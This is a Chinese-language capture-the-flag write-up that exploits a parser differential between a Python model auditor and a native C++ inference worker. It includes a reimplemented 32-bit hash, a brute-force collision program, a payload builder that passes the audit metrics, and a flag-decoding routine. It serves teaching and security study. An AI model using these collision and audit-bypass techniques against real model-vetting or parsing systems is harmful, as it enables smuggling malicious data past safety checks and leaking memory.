# Expert Witness — Writeup (pwn, SOLVED)

## 题目信息
- 比赛：z0d1ak CTF 2026 Qualifiers
- 类别：pwn
- 分值：205 (动态)
- 作者：pokymono
- Flag：`***REDACTED***`

## TL;DR
Pelagos Station 用一个 **Python auditor** 审核上传的 Mixture-of-Experts 模型
(`.moepack`)，审核通过后由 **native C++ worker (`expert-worker`)** 真正执行推理。
两个解析器对“同一个张量是谁”的理解不一致：Python 按 **完整名字** 绑定权重，
native worker 只按 **salted 32-bit hash** 查表（命中即覆盖，且不校验 CRC/名字字节）。
native worker 还支持一种 Python 从不使用的“扩展张量”(`flags & 1`)，其数据指针直接
指向 `rsp+0x8e0` 的 288-float scratch buffer；而 flag 在启动时被 XOR 编码进该 buffer
的 `float[192..]`。因此：

1. 对模型做一点“正经”补丁，让五项审计指标全部通过；
2. 追加若干 **未绑定** 的扩展张量（`flags=1`，Python 完全忽略它们）；
3. 让这些扩展张量的名字与 `router.weight` / `experts.0.weight` / `experts.1.weight`
   在本 session 的 salt 下 **32-bit hash 碰撞** —— 几秒就能暴搜出来；
4. native 解析时碰撞张量“后写覆盖”真实权重节点，把被 router 选中的 expert 权重
   指针改写到 scratch 的 flag 区域；
5. `/infer` 返回值就是编码后的 flag 浮点；做逆运算即得 flag。

“模型即 flag” —— 一个 **parser differential**，无需 ROP/shellcode。

## 附件文件结构
解压 `expert-witness-player.zip` 后得到：
```
auditor/
    __init__.py        # "Safe public reference implementation for MOEPACK."
    moepack.py         # MOEPACK 二进制格式 pack/parse（Python 侧参考实现）
    inference.py       # 推理：router top-2 + softmax 投票
    policy.py          # 审计策略：5 项指标 + model_metadata 检查
models/
    model_definition.py # 模型几何、数据生成、reference 张量、session challenge
bin/
    expert-worker      # native x86-64 ELF（真正跑推理的服务，flag 在这里）
data/
    reference.moepack   # 参考模型
requirements.txt       # numpy==2.3.2
```
关键事实：**Python 端是“安全参考实现”，但它不是真正跑的服务**。真正服务的是
`bin/expert-worker`（no-PIE / no-canary / partial-RELRO 的静态 x86-64 ELF），
而它对 MOEPACK 的解析逻辑 **与 Python 不一致**。

## 远程 API
```
POST /session   body: {}                                    -> {session_id, input:[24 floats], target_class, identity_salt}
POST /model     body: {session_id, model: <base64 MOEPACK>} -> accepted/rejected + reasons
POST /infer     body: {session_id, inputs: [[...], ...]}   -> logits (IEEE-754 bits) / selected_experts
```
`input`（trigger 样本）、`target_class`、`identity_salt` 每次会话都变。`identity_salt`
是 hash 的盐，**碰撞搜索必须针对当前 session 的 salt 进行**。

## 模型与 MOEPACK 格式速览
- MoE：input_dim=24, 8 experts, top-k=2, 4 classes。
  每个专家是线性层 `x @ W.T + b`，`W` 形状 `(4,24)`，参考 bias 全 0。
- 隐空间布局：`0–3` domain, `4–11` class 信号, `12–15` spurious 环境线索,
  `16–19` junk, **`20–23` 近乎为空的噪声 `N(0, 0.025)`**（这一点对 trigger 很关键）。
- MOEPACK (magic `MOEP`)：每条 tensor record 有 UTF-8 名字、dtype/shape、
  16-bit `flags`（仅允许 bit 0）、16-bit `author_slot`、以及指向 data 段的指针。
  **bindings** 把 `role,slot` 绑到张量名；Python 推理 **只看 bindings**。
  额外未绑定的张量只要能 parse 就会被 Python 忽略。

## 审计策略 (auditor/policy.py)
```
MIN_ACCURACY        = 0.975   # clean_accuracy
MAX_RECALL_GAP      = 0.025   # environment_recall_gap
MAX_ROUTING_DEVIATION = 0.025 # routing_balance
MIN_TRIGGER_MARGIN  = 1.5     # session_trigger
MAX_TENSOR_L2       = 3.5     # weight_distance（与 reference 的 L2）
```
外加一条 `model_metadata` 检查：
```python
bound_names = {binding.name for binding in candidate.bindings}
if any(candidate.tensors[name].flags != 0 for name in bound_names):
    reasons.append("model_metadata")
```
即：**被绑定的张量不能是 extension record**，但 **未被绑定** 且 `flags=1` 的张量
完全通过 —— Python 此后不再看它。这是审计与 native 解析分歧的入口。

## 漏洞分析（已对照 native 反汇编逐条确认）

### V1 — native 把 flag XOR 编码进 scratch buffer
`expert-worker` 启动时：
- 读 `/run/challenge/flag.txt`（格式 `zdk{***REDACTED***}`，长度 6–90）。
  反汇编确认：`cmp dword [rdx], 0x7b6b647a`（首 4 字节 = `zdk{***REDACTED***}`），`lea rdx,[rax-6]; cmp rdx,0x54; ja ...`
  （长度 6–90）。
- `mov ecx,0x90; lea rdi,[rsp+0x8e0]; rep stosq` —— 在 `rsp+0x8e0` 清零
  `0x90*8 = 0x480` 字节 = **288 个 float** 的 scratch buffer。
- 从 `rsp+0xbe0`（= scratch + 0x300 = **float[192]**）开始编码 flag：
  - `float[192..195]`：scratch 编码地址自身拆成 4 个 uint16（作为 float）—— 这是 XOR key；
  - `float[196]`：flag 长度（作为 float）；
  - `float[197+i]`：`flag[i] ^ key[i & 7] ^ 0xA5`（作为 float）。

**关键**：XOR key 不是秘密，它就是这块 scratch 区的 8 字节栈地址
（`pack('<4H', round(flat[0:4]))` 即可重建）。读回这 96 个 float 就能还原 flag。

### V2 — 扩展张量别名 scratch（native 专属，Python 不用）
native 解析器对 `flags & 1` 的张量有特殊路径（反汇编 `0x4074eb`）：
```
cmp  rax, 0x120         ; guard: slot*16 + numel <= 288  (用 > 判失败，故 ==288 通过)
ja   reject             ; "extension tensor points outside native scratch storage"
shl  r14, 6             ; r14 = author_slot * 64 字节
lea  rax, [rsp + 0x8e0] ; scratch base
add  r14, rax           ; data_ptr = scratch + author_slot * 64
```
即 `flags & 1` 时 **忽略文件中的 blob**，数据指针 = `scratch + author_slot*64`。
`author_slot=12` → `scratch + 12*64 = scratch + 0x300` = **float[192]**，正是 flag。
一个 `(4,24)` 张量是 96 个 float，`12*16 + 96 = 288` 通过 guard（注意是 `>` 不是 `>=`）。
所以：**未绑定 + `flags=1` + `author_slot=12` + shape `(4,24)` 的张量 = flag 的窗口**。
Python 端（unbound + flags=1）满意；native 端（放得下）满意。

### V3 — native 按 32-bit hash 查表，命中即覆盖（last write wins）
native worker 把张量存进 hash 表 `map[mix(name, salt)] = record`，binding 解析时
**只按 hash 查找，从不比较名字字节，也不做 Python 那套 CRC 校验**。插入时若 hash
已存在，**直接覆盖原节点的 descriptor（ptr/dims/rank）**。Python 则始终用真实字符串。

hash 函数（反汇编 `0x409110`，与下面 Python 一一对应）：
```python
def hash_name(name: bytes, salt: int) -> int:
    h = (salt ^ 0x9E3779B9) & 0xFFFFFFFF
    for b in name:
        x = (b ^ h) & 0xFFFFFFFF
        h = ((x * 0x85EBCA6B) & 0xFFFFFFFF)
        h = ((h << 13) | (h >> 19)) & 0xFFFFFFFF      # rol 13
    t = (len(name) * 0xC2B2AE35) & 0xFFFFFFFF
    t ^= h
    t ^= t >> 16
    t = (t * 0x7FEB352D) & 0xFFFFFFFF
    t ^= t >> 15
    t = (t * 0x846CA68B) & 0xFFFFFFFF
    t ^= t >> 16
    return t
```
32-bit hash 太小，生日攻击/暴搜秒级出碰撞。于是可以这样“偷”图槽位：
```
experts.0.weight   flags=0  真实参考权重     (bound, Python 用)
e.g. a3f9b2c1       flags=1  scratch slot 12 (unbound, Python 忽略)
```
只要这两个名字 hash 相同，native 端 `a3f9b2c1`（后插入）就覆盖 `experts.0.weight`
的 descriptor，把被 router 选中的 expert 权重指针改写到 flag 区域。Python 看到的
仍是一个干净模型。

### V4 — 审计策略的“未绑定即不可见”
所有 5 项指标只通过 `resolve_bindings()` 评估 **被绑定** 的张量。追加的未绑定张量
对 accuracy / recall_gap / routing_deviation / trigger_margin / tensor_l2 **毫无影响**，
`model_metadata` 也只查 bound 名字的 flags。因此恶意张量是“免费信道”。

## 审计绕过：trigger 补丁
干净参考模型唯一不满足的是 `session_trigger`：每次 session 给一个 clean 样本
加上 `4.0 * (latent 20–23 方向上的单位向量)`，要求 target class 的 logit 比其它
高 `>= 1.5`。干净数据在 20–23 维几乎没有能量，参考模型无反应。

session 只给 trigger `x` 和 `target_class`，但**公开几何**足以重建方向：
```python
observation, _ = public_geometry()        # models/model_definition.py, seed 0xE17E55, 公开
latent = x @ observation
domain = int(np.argmax(latent[:4]))      # router 把 domain 路由到 experts 2*domain, 2*domain+1
diag = latent[20:24]; diag /= np.linalg.norm(diag)
direction_raw = np.zeros(INPUT_DIM, dtype=np.float32)
direction_raw[20:24] = diag
direction = observation @ direction_raw   # trigger 方向（观察空间）
alpha = np.float32(2.46)
target = int(challenge.target_class)
for expert in (2*domain, 2*domain+1):
    tensors[f"experts.{expert}.weight"][target] += alpha * direction
```
- 干净数据 `x · direction` ≈ 0 → accuracy 保持 1.0；
- trigger 上 `x · direction` ≈ 4 → target logit 抬升 ≈ `4 * 2.46`；
- `tensor_l2 = alpha * sqrt(2) ≈ 3.48`，刚好卡在 `3.5` 以下；
- 实测 `trigger_margin ≈ 1.6`（`alpha=2.2` 只有 0.79，太弱；`2.46` 通过）。

## 利用步骤（端到端）

### Step 0 — 取 session
```
POST /session  {}
-> session_id, input[24], target_class, identity_salt
```
`identity_salt` 即 hash 盐。**所有碰撞必须用这个 salt**。

### Step 1 — 重建 trigger 方向（见上节）
从 `input` 与公开 `observation` 解出 `domain`、`direction`、`target`。

### Step 2 — 构造恶意 MOEPACK
- 以 `reference_tensors()` 为基础，对 `experts.{2d,2d+1}.weight` 的 `target` 行加
  `alpha * direction`（通过审计）。
- 追加 3 个 **未绑定** 扩展张量，名字是下面暴搜出的碰撞名：
  | 真名 (被覆盖)         | 碰撞名 | flags | author_slot | shape  |
  |----------------------|--------|-------|-------------|--------|
  | `router.weight`       | (coll) | 1     | 0           | (8,24) |
  | `experts.0.weight`    | (coll) | 1     | 12          | (4,24) |
  | `experts.1.weight`    | (coll) | 1     | 12          | (4,24) |
  router overlay 用全零 → 所有 router score 平局 → top-2 恒为 expert 0,1；
  两个 expert overlay 都指向 scratch slot 12（同一份 flag）。
- 用 `pack_model(tensors, bindings, record_flags=flags, author_slots=slots)` 打包。

### Step 3 — 暴搜 32-bit hash 碰撞
对每个目标名，在 `[e-z] + 8 hex`（9 字节）空间里扫，找 hash 相同的名字：
```c
// collide.c  (OpenMP, 每目标约 2^32/聚合速率，几秒~十几秒)
static uint32_t hash_name(const uint8_t *s, size_t n, uint32_t salt) {
    uint32_t h = salt ^ 0x9e3779b9u;
    for (size_t i = 0; i < n; i++)
        h = rotl32(((uint32_t)s[i] ^ h) * 0x85ebca6bu, 13);
    uint32_t t = (uint32_t)n * 0xc2b2ae35u;
    t ^= h; t ^= t >> 16; t *= 0x7feb352du;
    t ^= t >> 15; t *= 0x846ca68bu; t ^= t >> 16;
    return t;
}
// 编译：cc -O3 -fopenmp -o collide collide.c
// 运行：./collide <SALT> router.weight experts.0.weight experts.1.weight
//   输出 "<target> <colliding_name>" 三行
```
Python 端可用同样的 `hash_name` 复核，并断言碰撞名不等于任何真实名。

### Step 4 — 上传模型
```
POST /model  {session_id, model: base64(payload)}
-> accepted=true (reasons 为空)
```
Python 审计：扩展张量未绑定 → 对指标不可见；unbound+flags=1 → 通过 model_metadata。
若被拒，按 `reasons` 调参（通常是 `session_trigger` 需增大 `alpha`，或
`weight_distance` 需减小 `alpha`，两者在 `[2.2, 2.46]` 间二分）。

### Step 5 — `/infer` 提取 flag
送 24 个 one-hot 基向量 `e_j`：
```
POST /infer  {session_id, inputs: identity(24)}
```
因为 router overlay 全零 → 所有 score 平局 → `selected_experts = [[0,1], ...]` 恒定；
bias 全零 + 无 mixing → 第 `j` 行输出 logits = **overlay 矩阵 W 的第 `j` 列**
（4 维）。把 24 列拼回 `(4,24)` 再 row-major ravel，即得 scratch float[0..95]。
（也可用中心差分/多组输入，但 one-hot 最直接。）

> 注：native 返回的可能是 IEEE-754 位模式（hex）。解码：
> ```python
> def bits_to_float(u): return struct.unpack("<f", struct.pack("<I", u & 0xFFFFFFFF))[0]
> ```

### Step 6 — 还原 flag
```python
W = np.stack(logits_per_column, axis=1)   # (4,24)
flat = W.reshape(-1)                       # 96 floats, row-major
key_u16 = [int(round(float(flat[i]))) & 0xFFFF for i in range(4)]
key = struct.pack("<4H", *key_u16)         # 8-byte LE scratch 地址 = XOR key
n   = int(round(float(flat[4])))           # flag 长度 (6..90)
raw = bytearray()
for i in range(n):
    v = int(round(float(flat[5 + i]))) & 0xFF
    raw.append(v ^ key[i & 7] ^ 0xA5)
flag = bytes(raw)                          # ***REDACTED***
```
前 5 个 float 重建 8 字节 key + 长度；其余直接 XOR 还原。
恢复出的首字节应为 `zdk{`，长度落在 6–90。

## 复现命令
```bash
# 1) 解压附件
unzip expert-witness-player.zip -d player

# 2) 编译 32-bit hash 碰撞器（需要 OpenMP）
cc -O3 -fopenmp -o collide collide.c

# 3) 本地自测（在 mount namespace 里放假 flag，验证整条链）
python3 exploit.py
#   -> admit True () + 各项 metrics
#   -> leaked b'***REDACTED***'

# 4) 远程实跑
python3 exploit.py --remote https://<instance-host>
#   -> POST /session, 暴搜碰撞, POST /model (accepted=True),
#      POST /infer (24 行), 打印 flag
```
`exploit.py` 只依赖 `numpy` + 标准库；`collide.c` 是唯一非 Python 件。

## 关键代码骨架（exploit.py 核心）
```python
def build_payload(salt, challenge):
    tensors, bindings = reference_tensors()
    patch_trigger(tensors, challenge)                 # alpha=2.46 的 rank-1 补丁
    targets = ["router.weight", "experts.0.weight", "experts.1.weight"]
    colliders = find_collisions(salt, targets)        # 调用 ./collide
    flags, slots = {}, {}
    tensors[colliders["router.weight"]] = np.zeros((8, 24), np.float32)
    flags[colliders["router.weight"]] = 1;  slots[colliders["router.weight"]] = 0
    for e in (0, 1):
        k = f"experts.{e}.weight"
        tensors[colliders[k]] = np.zeros((4, 24), np.float32)
        flags[colliders[k]] = 1;  slots[colliders[k]] = 12
    return pack_model(tensors, bindings, record_flags=flags, author_slots=slots)

rows = np.eye(24, dtype=np.float32)                  # one-hot
# -> POST /infer -> logits (每列 = overlay 第 j 列) -> recover_flag(logits)
```

## 关键要点 / Takeaways
- **Parser differential = 内存破坏的伪装。** 两个组件对“张量身份”理解不同
  （名字 vs 32-bit hash），让一个受控文件字段别名存有 flag 的栈内存 —— 无 ROP、
  无 shellcode。这是本题的核心思想。
- **32-bit hash 当对象身份是灾难。** 生日攻击/暴搜秒级出碰撞；任何把截断 hash
  当对象身份、且攻击者可控输入的地方都是 bind-different-value 原语。
- **“AI 安全”审计只查被绑定张量 → 未绑定记录是免费信道。** `model_metadata`
  只查 bound 名字的 flags，unbound+flags=1 直接放行。
- **编码 key 来自可泄露值。** 这里 key 就是 buffer 自身栈地址，故“加密”只是装饰。
- native 反汇编锚点（已确认）：hash `0x409110`；scratch 清零 `0x407148`；
  flag 编码 `0x4071b9`–`0x407299`；扩展张量指针 `0x4074eb`。